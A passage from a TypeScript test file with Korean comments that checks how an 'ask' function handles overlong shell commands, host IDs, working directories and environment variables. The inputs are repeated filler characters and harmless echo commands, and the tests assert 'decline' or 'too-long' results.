    expect(await ask(long)).toEqual({ message: '', answer: { kind: 'unavailable', why: 'too-long' } })
    expect((await ask(shell('a'.repeat(1830)))).answer).toEqual({ kind: 'decline' })
    expect(await ask({ argvCanonical: ['echo', ALEF + 'x'.repeat(3500)] })).toEqual({ message: '', answer: { kind: 'unavailable', why: 'too-long' } })
  })

  /** 값은 그대로도 이스케이프한 줄만으로도 실린다. 넘치는 것은 둘을 더했을 때다. */
  it.each<[string, (wide: string) => object]>([
    ['호스트', (hostId) => ({ hostId })],
    ['cwd', (cwd) => ({ cwd })],
    ['env 이름', (k) => ({ env: [[k, '1']] })],
    ['env 값', (v) => ({ env: [['A', v]] })],
  ])('%s 의 덧붙인 줄도 상한에 센다', async (_n, over) => {
    expect((await ask(over('a'.repeat(3900)))).answer).toEqual({ kind: 'decline' })
    expect((await ask(over(ALEF.repeat(700)))).answer).toEqual({ kind: 'decline' })
    expect(await ask(over(ALEF.repeat(900)))).toEqual({ message: '', answer: { kind: 'unavailable', why: 'too-long' } })
  })

  it('그런 줄 몇 개가 든 긴 스크립트는 그대로 물을 수 있다', async () => {
    const script = `${'x'.repeat(59)}\n`.repeat(55) + `echo "${(ALEF.repeat(4) + ' ').repeat(5)}"\n`.repeat(8)
    expect([...script].length).toBeGreaterThan(3500)
    const { message } = await ask(shell(script))
    expect(message.match(/\[\d+\] …"echo/g)).toHaveLength(8)
  })
})
